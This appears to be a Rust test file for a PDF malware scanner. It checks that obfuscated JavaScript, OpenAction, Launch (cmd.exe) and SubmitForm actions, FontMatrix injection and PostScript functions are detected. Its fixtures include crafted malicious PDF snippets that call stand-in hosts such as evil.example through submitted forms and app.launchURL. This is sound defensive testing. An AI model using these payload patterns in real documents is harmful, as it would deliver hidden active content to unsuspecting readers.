// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPLv3 section 7: see LICENSE_ADDITIONAL_TERMS.md in the repository root.

use super::*;

#[test]
fn name_normalisation() {
    let mut c = Counts::default();
    count_names(b"<< /J#61vaScript (app.alert(1)) /OpenAction 3 0 R /AA << >> >>", &mut c);
    assert_eq!(c.javascript, 1);
    assert_eq!(c.obfuscated, 1);
    assert_eq!(c.open_action, 1);
    assert_eq!(c.aa, 1);
    let mut c = Counts::default();
    count_names(b"/JSX /AAA /Launcher", &mut c);
    assert_eq!((c.javascript, c.aa, c.launch), (0, 0, 0), "prefixes must not match");
}

#[test]
fn strings() {
    assert_eq!(
        literal_string(b"(a\\(b\\)c (nested) \\101)", 0, 100).as_deref(),
        Some("a(b)c (nested) A")
    );
    assert_eq!(hex_string(b"<48656c6c6f>", 0, 100).as_deref(), Some("Hello"));
    assert_eq!(decode_pdf_text(&[0xFE, 0xFF, 0x04, 0x1F]), "П");
    assert_eq!(
        values_after(b"/Author (Ivan) /AuthorX (no) /Author<4142>", "Author", 10, 100),
        vec!["Ivan".to_owned(), "AB".to_owned()]
    );
}

fn zlib_stored(bytes: &[u8]) -> Vec<u8> {
    let mut out = vec![0x78, 0x01, 0x01];
    let len = u16::try_from(bytes.len()).unwrap_or(0);
    out.extend_from_slice(&len.to_le_bytes());
    out.extend_from_slice(&(!len).to_le_bytes());
    out.extend_from_slice(bytes);
    let mut s1: u32 = 1;
    let mut s2: u32 = 0;
    for &b in bytes {
        s1 = (s1 + u32::from(b)) % 65_521;
        s2 = (s2 + s1) % 65_521;
    }
    out.extend_from_slice(&((s2 << 16) | s1).to_be_bytes());
    out
}

#[test]
fn hex_escaped_keys_and_submit_form_urls_are_extracted() {
    assert_eq!(
        values_after(
            b"<< /U#52I (https://evil.example/u) /J#53 (app.alert(1)) >>",
            "URI",
            10,
            256
        ),
        vec!["https://evil.example/u".to_owned()]
    );
    assert_eq!(
        values_after(b"<< /J#53 (app.alert(1)) >>", "JS", 10, 256),
        vec!["app.alert(1)".to_owned()]
    );

    let pdf = b"%PDF-1.7\n\
1 0 obj << /S /Submit#46orm /#46 (https://evil.example/direct) >> endobj\n\
2 0 obj << /F << /FS /URL /F (https://evil.example/nested) >> /S /SubmitForm >> endobj\n\
3 0 obj << /#53/Submit#46orm/#46 4 0 R >> endobj\n\
4 0 obj << /FS /URL /F (https://evil.example/indirect) >> endobj\n\
5 0 obj << /Type /Action /S /Launch /F (cmd.exe) >> endobj\n%%EOF\n";
    let report = crate::scan_default(pdf);
    let targets: Vec<&str> = report.external_refs.iter().map(|r| r.target.as_str()).collect();
    assert!(targets.contains(&"https://evil.example/direct"), "{targets:?}");
    assert!(targets.contains(&"https://evil.example/nested"), "{targets:?}");
    assert!(targets.contains(&"https://evil.example/indirect"), "{targets:?}");
    assert!(!targets.contains(&"cmd.exe"), "{targets:?}");
}

#[test]
fn indirect_js_stream_is_resolved_for_analysis() {
    let js = b"app.launchURL('https://evil.example/p');";
    let compressed = zlib_stored(js);
    let mut pdf = b"%PDF-1.7\n\
1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n\
2 0 obj << /S /Java#53cript /J#53 3 0 R >> endobj\n"
        .to_vec();
    pdf.extend_from_slice(
        format!("3 0 obj << /Filter /FlateDecode /Length {} >>\nstream\n", compressed.len())
            .as_bytes(),
    );
    pdf.extend_from_slice(&compressed);
    pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");
    let report = crate::scan_default(&pdf);
    assert!(report.findings.iter().any(|f| f.kind == ThreatKind::PdfJavaScript));
    assert!(
        report.macros.iter().any(|m| m.source.contains("app.launchURL")),
        "expected indirect JS source in report.macros, got {:?}",
        report.macros
    );
}

#[test]
fn unresolved_indirect_js_keeps_default_severity_and_jbig2_wording_is_honest() {
    let pdf = b"%PDF-1.7\n\
1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n\
2 0 obj << /S /JavaScript /JS 99 0 R >> endobj\n\
3 0 obj << /Filter /JBIG2Decode /Length 0 >>\nstream\n\nendstream\nendobj\n%%EOF\n";
    let report = crate::scan_default(pdf);
    let js_finding = report
        .findings
        .iter()
        .find(|f| f.kind == ThreatKind::PdfJavaScript)
        .expect("PdfJavaScript finding");
    assert_eq!(js_finding.severity, ThreatKind::PdfJavaScript.default_severity());
    let jbig2_finding = report
        .findings
        .iter()
        .find(|f| f.kind == ThreatKind::UnsupportedFormat && f.detail.contains("JBIG2"))
        .expect("JBIG2 finding");
    assert!(jbig2_finding.detail.contains("not decoded by Arca's previewer"));
    assert!(!jbig2_finding.detail.contains("sandboxed decoder"));
}

#[test]
fn font_matrix_and_function_type_checks() {
    use crate::report::{Verdict, XRayReport};
    let fm_detail = "non-numeric token in /FontMatrix (font-matrix script injection class)";
    let ps_detail = "PostScript calculator function (/FunctionType 4)";
    let has = |r: &XRayReport, sev: Severity, msg: &str| {
        r.findings.iter().any(|f| {
            f.kind == ThreatKind::PdfJavaScript && f.severity == sev && f.detail.contains(msg)
        })
    };
    for clean in [
        b"%PDF-1.7\n1 0 obj << /Type /Font /FontMatrix [0.001 0 0 0.001 0 0] >> endobj\n%%EOF\n"
            .as_slice(),
        b"%PDF-1.7\n1 0 obj << /Type /Font /FontMatrix 5 0 R >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix % ok\n[0.001 -0 .5 1. % c\n0 0] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FunctionType 2 /FunctionType 40 >> endobj\n%%EOF\n",
    ] {
        let r = crate::scan_default(clean);
        assert_eq!(r.verdict, Verdict::Clean, "{:?}", r.findings);
    }
    for bad in [
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0.001 0 0 0.001 0 (qa-test)] >> endobj\n%%EOF\n"
            .as_slice(),
        b"%PDF-1.7\n1 0 obj << /F#6fntMatrix [0 0 0 0 0 (x)] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0 0 0 0 0 <61>] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0 0 0 0 0 /A] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0 0 0 0 0 tok] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0 0 0 0 0 0;] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0.001 [0] 0 0 0 0] >> endobj\n%%EOF\n",
        b"%PDF-1.7\n1 0 obj << /FontMatrix [0 0 0 0 0 0",
    ] {
        let r = crate::scan_default(bad);
        assert_eq!(r.verdict, Verdict::ActiveContentNeutralized);
        assert!(has(&r, Severity::Critical, fm_detail));
    }
    let dup = b"%PDF-1.7\n1 0 obj << /FontMatrix [(a)] /FontMatrix [(b)] >> endobj\n%%EOF\n";
    let dup_r = crate::scan_default(dup);
    assert_eq!(dup_r.findings.iter().filter(|f| f.detail.contains(fm_detail)).count(), 1);
    assert!(dup_r.findings.iter().any(|f| f.detail.contains("(2 occurrences)")));
    for ps in [
        b"%PDF-1.7\n1 0 obj << /FunctionType 4 >> endobj\n%%EOF\n".as_slice(),
        b"%PDF-1.7\n1 0 obj << /F#75nctionType 4>> endobj\n%%EOF\n",
    ] {
        let r = crate::scan_default(ps);
        assert_eq!(r.verdict, Verdict::ActiveContentNeutralized);
        assert!(has(&r, Severity::High, ps_detail));
    }
    let inner = zlib_stored(b"<< /FontMatrix [0 0 0 0 0 (x)] /FunctionType 4 >>");
    let mut pdf = b"%PDF-1.7\n1 0 obj << /Filter /FlateDecode /Length ".to_vec();
    pdf.extend_from_slice(format!("{} >>\nstream\n", inner.len()).as_bytes());
    pdf.extend_from_slice(&inner);
    pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");
    let sr = crate::scan_default(&pdf);
    assert_eq!(sr.verdict, Verdict::ActiveContentNeutralized);
    assert!(has(&sr, Severity::Critical, fm_detail));
    assert!(has(&sr, Severity::High, ps_detail));
}
